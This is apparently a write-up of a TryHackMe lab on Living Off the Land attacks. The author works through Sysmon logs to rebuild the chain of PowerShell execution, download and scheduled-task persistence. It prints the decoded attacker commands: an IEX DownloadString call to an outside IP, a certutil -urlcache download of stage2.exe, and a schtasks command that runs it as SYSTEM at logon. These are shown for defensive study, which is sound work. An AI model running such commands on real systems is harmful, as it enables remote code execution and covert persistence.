# Day 18: Homemade

**Room:** https://tryhackme.com/room/livingofftheland-aoc2026-c6bd7rx4o6

## Objectives

- Understand what Living Off the Land (LOTL) is and why attackers abuse trusted Windows tools (LOLBins) instead of custom malware.
- Learn why LOTL attacks evade traditional antivirus and blend into normal admin activity.
- Analyse Sysmon logs to reconstruct a fileless attack chain from execution to download to persistence.

---

## Task 1 - Introduction

I started the lab machine given in the task.

![Virtual environment set up with the lab machine running](screenshots/1-environment-setup.png)

---

## Task 2 - Living Off the Land

**Q:** What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?

**A:** `L****S`

---

## Task 3 - From Phishing to LOTL Execution

**Q:** Which process is the parent of `powershell.exe` in the Sysmon log?

**A:** `e*******.**e`

I opened `task3-logs.evtx` from the desktop in Event Viewer and selected the **Event ID 1** (Process Create) entry. In the **General** panel I found the `powershell.exe` process, the command it ran, and its parent process under `ParentImage`. The command line uses `-nop -w hidden -ec <Base64>`, which means no profile, hidden window and an encoded command.

![Sysmon Event ID 1 with the ParentImage highlighted](screenshots/2-sysmon-event1-parent-explorer.png)

**Q:** After decoding the Base64 command, what URL does the script attempt to download from?

**A:** `http://***.***.***.*/******.ps1`

I used CyberChef with **From Base64**, followed by **Decode text** with the `UTF-16LE` encoding, to decode the command. The result was:

```powershell
iEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')
```

![CyberChef decoding the Base64 PowerShell command](screenshots/3-cyberchef-base64-decode.png)

**Q:** Which PowerShell command did the attacker use to run the downloaded script directly in memory?

**A:** `I*X` (`Invoke-Expression`)

---

## Task 4 - Downloading the Malicious Executable

**Q:** What `certutil` flag combination is being abused here to download a file instead of caching a certificate?

**A:** `-u******* -***** -*`

`certutil` is meant for handling certificates, but these flags let it download any file over HTTP(S). The Sysmon Event ID 1 in `task4-logs` shows the command:

```
"C:\Windows\system32\certutil.exe" -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe
```

![Sysmon Event ID 1 showing the certutil command](screenshots/4-sysmon-certutil-command.png)

**Q:** Where is the file written to disk as a result of the command?

**A:** `C:\*******\******.**e`

The Sysmon **Event ID 11** (File created) entry shows the `TargetFilename`. The attacker deliberately chose this folder to make `stage2.exe` look like a legitimate Windows program, since many real system files live there.

![Sysmon Event ID 11 showing the TargetFilename](screenshots/5-sysmon-file-created-stage2.png)

---

## Task 5 - Keeping Access

**Q:** What native Windows utility is used to establish persistence in this stage?

**A:** `s*******.**e`

In `task5-logs`, the Sysmon event shows the command:

```
"C:\Windows\system32\schtasks.exe" /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f
```

The command line has several red flags:

- `/tn WindowsUpdateCheck`: The task name, chosen to look boring and official so it blends in with the many real Windows Update tasks.
- `/ru SYSTEM`: Runs the task as SYSTEM, the most powerful account on Windows.
- `/tr` (task run): Points to the exact `stage2.exe` file that `certutil` downloaded in the previous task.
- The `ParentCommandLine` shows that `schtasks.exe` was started by the same encoded PowerShell command found in Task 3.

![Sysmon event showing the schtasks command and its encoded PowerShell parent](screenshots/6-sysmon-schtasks-persistence.png)

### User context

**Q:** What user context does the scheduled task run as?

**A:** `S****M`

---

## Attack Chain Summary

| Stage | What happened | Tool abused |
|---|---|---|
| 1. Execution | A hidden, Base64-encoded PowerShell command started from `explorer.exe` | `powershell.exe` |
| 2. In-memory download | The script was downloaded from `http://179.197.236.7/update.ps1` and run directly in memory | `IEX` |
| 3. Payload download | `stage2.exe` was downloaded and written to `C:\Windows` | `certutil.exe` |
| 4. Persistence | A scheduled task named `WindowsUpdateCheck` runs `stage2.exe` as SYSTEM at logon | `schtasks.exe` |
